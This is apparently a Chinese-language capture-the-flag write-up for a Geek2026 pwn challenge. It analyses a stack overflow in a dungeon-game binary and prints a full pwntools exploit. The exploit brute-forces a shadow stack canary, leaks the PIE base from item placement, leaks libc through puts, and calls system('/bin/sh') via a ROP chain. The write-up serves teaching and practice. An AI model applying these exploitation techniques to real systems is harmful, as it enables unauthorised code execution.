---
title: "愛の代価"
date: 2026-12-20
weight: 7
tags:
  - "Geek2026"
  - "Pwn"
  - "Misc"
  - "week2"
  - "中等"
  - "ret2libc"
  - "canary绕过"
  - "模拟"
  - "哈希表"
link: https://www.ctfplus.cn/problem-detail/2130585389398757376/description?problemBankId=2130585360722300928
---
1. 运行程序，可知主角位于`16x16`大小的地牢，游戏内暂时没有找到“离开地牢”等线索；
2. 使用`DIE`检查程序，未加壳，`AMD64`编码，使用`C`语言编写；
3. 使用`checksec`检查保护，`RELRO`完全开启，栈金丝雀、`NX`、`PIE`均开启；
	<img src="img-01.png" alt="" loading="lazy">
4. 使用`IDA`打开文件，发现有一个名为`overflow_frame`的疑似漏洞函数；
5. 分析完成的`overflow_frame`函数：
	```c
	__int64 overflow_frame()
	{
	  unsigned __int64 canary; // rax
	  unsigned int preset_length; // [rsp+8h] [rbp-278h] BYREF
	  signed int lenth_sum; // [rsp+Ch] [rbp-274h]
	  unsigned __int64 xored_canary; // [rsp+10h] [rbp-270h]
	  unsigned __int64 useless_canary; // [rsp+18h] [rbp-268h]
	  unsigned __int64 origin_canary; // [rsp+20h] [rbp-260h]
	  ssize_t once_length; // [rsp+28h] [rbp-258h]
	  BYTE input[576]; // [rsp+30h] [rbp-250h] BYREF 溢出点
	  unsigned __int64 xored_st_canary; // [rsp+270h] [rbp-10h]
	  unsigned __int64 origin_st_canary; // [rsp+278h] [rbp-8h]
	
	  origin_st_canary = __readfsqword(0x28u);
	  canary = canary_generate();
	  origin_canary = canary;
	  LOBYTE(canary) = canary ^ 0x90;               // 对canary进行异或处理
	  xored_canary = canary;
	  preset_length = 0;
	  lenth_sum = 0;
	  xored_st_canary = canary;
	  printf("  读取长度：");
	  fflush(stdout);                               // 刷新缓冲区
	  if ( !read_line(input, 64) )                  // 先向input读入至多64字节
	    return 0xFFFFFFFFLL;
	  if ( sscanf(input, "%d", &preset_length) == 1 && preset_length <= 0x522 )// 把input解析成一个整型作为preset_length
	  {
	    while ( lenth_sum < preset_length )         // 读满preset_length
	    {
	      once_length = read(0, &input[lenth_sum + 64], (preset_length - lenth_sum));// 向input追加
	      if ( once_length <= 0 )
	        break;
	      lenth_sum += once_length;
	    }
	    useless_canary = xored_st_canary;
	    if ( xored_st_canary != xored_canary )      // 判断stack_canary是否与预留的xored_canary相同
	      longjmp(canary_jmp, 1);
	    puts("  影子 canary 吻合。");
	    fflush(stdout);
	    return 1;
	  }
	  else
	  {
	    puts("  长度无效。");
	    return 0xFFFFFFFFLL;
	  }
	}
	```
6. 调用链分析：
	<img src="img-02.png" alt="" loading="lazy">
	1. `main -> open_bag`：打印`> `后输入`bag`即可跳转进入`open_bag`函数；
	2. `open_bag -> shadow_read`：
		1. 需要先满足条件`bag[0] && book_reads > 14 && !code_used`，才可打印隐藏选项并跳转`shadow_read`；
		2. 背包有物品时`bag[0]`即可满足；
		3. 查找交叉引用，可知`book_reads`仅有一处写入，位于`use_item`函数，而`code_used`仅在 `reset_run`函数被赋初值`0`；
			<img src="img-03.png" alt="" loading="lazy">
			<img src="img-04.png" alt="" loading="lazy">
		4. 为满足条件，需要在`open_bag`函数中使用`idx = 0`的物品（即福音魔法书）`15`次，并避免触发死亡（会清空背包及其他数据）；
		5. 满足三个条件后，在`bag`函数输入`4`或`code`即可跳转到`shadow_read`；
	3. `shadow_read -> overflow_frame`：
		1. 如果`overflow_frame`因为`canary`校验失败而跳转，则返回`open_bag`；
		2. 否则进入`overflow_frame`；
7. 漏洞分析：
	- `sscanf`读入一个整数作为`read`的长度限制，其最大值为`0x522`，远大于`input`到`return_address`的距离`0x258`（由于`read`偏移了`0x40`，故实际距离为`0x218`），存在栈溢出漏洞；
	- `saved_rbp`与缓冲区间存在两个栈金丝雀，`xored_stack_canary`和`origin_stack_canary`；
	- `xored_stack_canary`校验失败后，会执行`longjmp(canary_jmp, 1)`直接返回上层函数；
	- 由调用链可知，`overflow_frame`中`canary`校验失败会返回`open_bag`，再次输入`code`或`4`即可回到`overflow_frame`，该过程不会改变`canary`的值，故具备爆破`canary`可能性；
	- 爆破`canary`：
		- 从缓冲区逐字节覆盖`xored_stack_canary`；
		- 当覆盖第一字节时后续字节并未变更，此时若第一字节正确，则整个`canary`正确，程序打印`  影子 canary 吻合。`；
		- 同理，逐字节测试即可得到整个`xored_stack_canary`实际值；
	- 泄露程序基址：
		- `init_board`函数将`main`函数实际地址转换成物品刷新点坐标；
			```c
			unsigned __int64 init_board()
			{
			  int real_id; // eax
			  int idx; // [rsp+Ch] [rbp-54h]
			  int column; // [rsp+10h] [rbp-50h]
			  int row; // [rsp+14h] [rbp-4Ch]
			  int id; // [rsp+18h] [rbp-48h]
			  int (__fastcall *p_main)(int, const char **, const char **); // [rsp+20h] [rbp-40h] BYREF
			  int (__fastcall **p_p_main)(int, const char **, const char **); // [rsp+28h] [rbp-38h]
			  _DWORD items[10]; // [rsp+30h] [rbp-30h]
			  unsigned __int64 canary; // [rsp+58h] [rbp-8h]
			
			  canary = __readfsqword(0x28u);
			  memset(board, 0, sizeof(board));
			  p_main = main;
			  p_p_main = &p_main;
			  items[0] = 0;
			  items[1] = 6;
			  items[2] = 5;
			  items[3] = 4;
			  items[4] = 3;
			  items[5] = 2;
			  items[6] = 1;
			  items[7] = 7;
			  for ( idx = 0; idx <= 7; ++idx )
			  {
			    id = items[idx];
			    if ( id )
			    {
			      if ( id == 7 )
			        real_id = 0;
			      else
			        real_id = items[idx];
			    }
			    else
			    {
			      real_id = 7;                              // 交换0和7两个位置的元素的id，整体倒序排列
			    }
			    column = (*(p_p_main + real_id) >> 4) & 0xF;// 列
			    row = *(p_p_main + real_id) & 0xF;          // 行
			    while ( board[16 * row + column] )          // 若被占用
			    {
			      column = (column + 1) % 16;               // 先向右寻找
			      if ( !column )                            // 未果
			        row = (row + 1) % 16;                   // 换行（实质是哈希表的线性探测法）
			    }
			    board[16 * row + column] = id + 1;          // 放置
			  }
			  return canary - __readfsqword(0x28u);
			}
			```
			<img src="img-05.png" alt="" loading="lazy">
			<img src="img-06.png" alt="" loading="lazy">
		- 游戏开始后遍历全图，发现物品后根据映射关系（如上图）即可计算`main`实际地址及程序基址；
			```python
			# 泄露main_addr  
			ITEMS = {0:'福音魔法书', 1:'多瑙的红素萤石', 2:'凛月的水晶',3:'清透明月的顽石', 4:'碧波翡翠', 5:'避死之书',6:'被撕去多页的日记', 7:'强效药水'}  
			LAY_ORDER = [0, 6, 5, 4, 3, 2, 1, 7] # 摆放顺序  
			BYTE_IDX = {0:7, 7:0, 1:1, 2:2, 3:3, 4:4, 5:5, 6:6} # 物品id与地址字节映射表  
			  
			while True:  
			    io = process("./pwn")  
			    # io = remote("nc1.ctfplus.cn", 46764)  
			    io.sendlineafter(b'> ', b'grab') # 捡福音魔法书  
			    io.recvuntil(b'> ')  
			  
			    item_pos = {}  
			    x = y = 0  
			    item_pos["福音魔法书"] = (0, 0)  
			    for row in range(16):  
			        delta_x = 1 if not row % 2 else -1  
			        for col in range(15):  
			            x += delta_x  
			            io.sendline(b'd' if delta_x > 0 else b'a') # 左/右移  
			            output = io.recvuntil(b'> ')  
			            if "你发现这里有".encode() in output:  
			                item_pos[output.split("这里有".encode())[1].split('。'.encode())[0].strip().decode()] = (x, y)  
			        if row < 15:  
			            y += 1  
			            io.sendline(b's') # 下移  
			            output = io.recvuntil(b'> ')  
			            if "你发现这里有".encode() in output:  
			                item_pos[output.split("这里有".encode())[1].split('。'.encode())[0].strip().decode()] = (x, y)  
			  
			    item_map = [0]*256  
			    main_addr_bytes = [0] * 8  
			  
			    for item in LAY_ORDER:  
			        xi, yi = item_pos[ITEMS[item]]  
			        idx = yi*16 + xi  
			  
			        st = idx # 连续段的起始点（因为main_addr重复字节多，所以相邻元素极大概率是冲突导致）  
			        while st > 0 and item_map[st - 1]:  
			            st -= 1  
			  
			        column = st & 0xf  
			        row = st >> 4  
			        b = (column << 4) | row  
			  
			        bi = BYTE_IDX[item]  
			        if bi == 0:  # pie基址低12位恒为0，故main_addr和main_offset低位2字节相同，为0x7a  
			            b = 0x7a  
			  
			        main_addr_bytes[bi] = b  
			        item_map[idx] = 1 # 标志该位置已占用  
			  
			    main_addr = sum(main_addr_bytes[i] << (8*i) for i in range(8))  
			    base_addr = main_addr - main_offset  
			  
			    if base_addr & 0xFFF: # 页对齐校验  
			        log.warning("页对齐错误")  
			        io.close()  
			        continue  
			  
			    break
			```
8. 利用流程：
	1. 在出生点输入`grab`捡起**福音魔法书**；
	2. 从`0,0`出发遍历`grab`所有格子，如果捡到物品则记录方位并记录对应地址；
	3. 输入`bag`进入背包界面，重复输入`15`次`1 1`，使用魔法书`15`次，触发隐藏选项；
	4. 程序提示**好像书页里多出一个隐藏选项**，输入`4`进入`overflow_frame`函数；
	5. 爆破`canary`；
	6. 程序提供了`pop_rdi_ret`和`ret_gadget`，此外可通过**漏洞分析**中的方法泄露程序基址；
	7. `libc`则提供了`system`和`"/bin/sh"`，但是基址未知，可以通过泄露`puts`等函数实际地址计算基址；
	8. 第一次栈溢出：利用`puts`泄露`libc`基址；
	9. 第二次栈溢出：利用`system`拿到`shell`；
	- 完整`exp`：
		```python
		from pwn import *  
		  
		context.arch = "amd64"  
		context.log_level = "info"  
		context.os = "linux"  
		  
		libc = ELF('./libc.so.6')  
		  
		main_offset = 0x004B7A  
		open_bag_offset = 0x004661  
		pop_rdi_offset = 0x002647  
		ret_offset = 0x002649  
		puts_plt_offset = 0x002200  
		puts_got_offset = 0x08F18  
		  
		# 泄露main_addr  
		ITEMS = {0:'福音魔法书', 1:'多瑙的红素萤石', 2:'凛月的水晶',3:'清透明月的顽石', 4:'碧波翡翠', 5:'避死之书',6:'被撕去多页的日记', 7:'强效药水'}  
		LAY_ORDER = [0, 6, 5, 4, 3, 2, 1, 7] # 摆放顺序  
		BYTE_IDX = {0:7, 7:0, 1:1, 2:2, 3:3, 4:4, 5:5, 6:6} # 物品id与地址字节映射表  
		  
		while True:  
		    io = process("./pwn")  
		    # io = remote("nc1.ctfplus.cn", 46764)  
		    io.sendlineafter(b'> ', b'grab') # 捡福音魔法书  
		    io.recvuntil(b'> ')  
		  
		    item_pos = {}  
		    x = y = 0  
		    item_pos["福音魔法书"] = (0, 0)  
		    for row in range(16):  
		        delta_x = 1 if not row % 2 else -1  
		        for col in range(15):  
		            x += delta_x  
		            io.sendline(b'd' if delta_x > 0 else b'a') # 左/右移  
		            output = io.recvuntil(b'> ')  
		            if "你发现这里有".encode() in output:  
		                item_pos[output.split("这里有".encode())[1].split('。'.encode())[0].strip().decode()] = (x, y)  
		        if row < 15:  
		            y += 1  
		            io.sendline(b's') # 下移  
		            output = io.recvuntil(b'> ')  
		            if "你发现这里有".encode() in output:  
		                item_pos[output.split("这里有".encode())[1].split('。'.encode())[0].strip().decode()] = (x, y)  
		  
		    item_map = [0]*256  
		    main_addr_bytes = [0] * 8  
		  
		    for item in LAY_ORDER:  
		        xi, yi = item_pos[ITEMS[item]]  
		        idx = yi*16 + xi  
		  
		        st = idx # 连续段的起始点（因为main_addr重复字节多，所以相邻元素极大概率是冲突导致）  
		        while st > 0 and item_map[st - 1]:  
		            st -= 1  
		  
		        column = st & 0xf  
		        row = st >> 4  
		        b = (column << 4) | row  
		  
		        bi = BYTE_IDX[item]  
		        if bi == 0:  # pie基址低12位恒为0，故main_addr和main_offset低位2字节相同，为0x7a  
		            b = 0x7a  
		  
		        main_addr_bytes[bi] = b  
		        item_map[idx] = 1 # 标志该位置已占用  
		  
		    main_addr = sum(main_addr_bytes[i] << (8*i) for i in range(8))  
		    base_addr = main_addr - main_offset  
		  
		    if base_addr & 0xFFF: # 页对齐校验  
		        log.warning("页对齐错误")  
		        io.close()  
		        continue  
		  
		    break  
		open_bag_addr = base_addr + open_bag_offset  
		pop_rdi_addr = base_addr + pop_rdi_offset  
		ret_addr = base_addr + ret_offset  
		puts_plt_offset = base_addr + puts_plt_offset  
		puts_got_offset = base_addr + puts_got_offset  
		  
		# 翻书15次  
		io.sendline(b'bag')  
		for i in range(15):  
		    io.sendlineafter(b'bag> ', b'1 1')  
		  
		# 爆破canary  
		padding = b'a' * (0x250-0x40-0x10)  
		  
		xored_canary = b''  
		  
		for i in range(8):  
		    for b in range(256):  
		        io.sendline(b'4')  
		        payload = padding + xored_canary + bytes([b])  
		        length = str(len(payload)).encode()  
		        io.sendlineafter('读取长度：'.encode(), length)  
		        io.send(payload)  
		        log.info('byte%d 试到 %x',i, b)  
		        if '影子 canary 吻合。'.encode() in io.recvuntil(b'bag> '):  
		            xored_canary += bytes([b])  
		            break  
		  
		original_canary = p64(u64(xored_canary) ^ 0x90)  
		  
		  
		puts_offset = libc.symbols['puts']  
		system_offset = libc.symbols['system']  
		binsh_offset = 0x1CC42F  
		  
		  
		payload_head = padding + xored_canary + original_canary + b'A'*8  
		  
		# 第一次利用  
		payload_1 = payload_head + p64(ret_addr) + p64(pop_rdi_addr) + p64(puts_got_offset) + p64(ret_addr) +  p64(puts_plt_offset) + p64(open_bag_addr)  
		io.sendline(b'4')  
		io.sendlineafter('读取长度：'.encode(), str(len(payload_1)).encode())  
		io.send(payload_1)  
		  
		io.recvuntil('影子 canary 吻合。\n'.encode())  
		puts_addr = u64(io.recvuntil(b'\n', drop=True).ljust(8, b'\x00'))  
		libc_base = puts_addr - puts_offset  
		  
		system_addr = libc_base + system_offset  
		binsh_addr = libc_base + binsh_offset  
		  
		# 第二次利用  
		payload_2 = payload_head + p64(ret_addr) + p64(pop_rdi_addr) + p64(binsh_addr) + p64(system_addr)  
		io.sendlineafter(b'bag> ', b'4')  
		io.sendlineafter('读取长度：'.encode(), str(len(payload_2)).encode())  
		io.send(payload_2)  
		  
		io.interactive()
		```
	- 拿到`flag:SYC{0ccf418d-38f4-4ef5-bd39-735bf4db67da}`
		<img src="img-07.png" alt="" loading="lazy">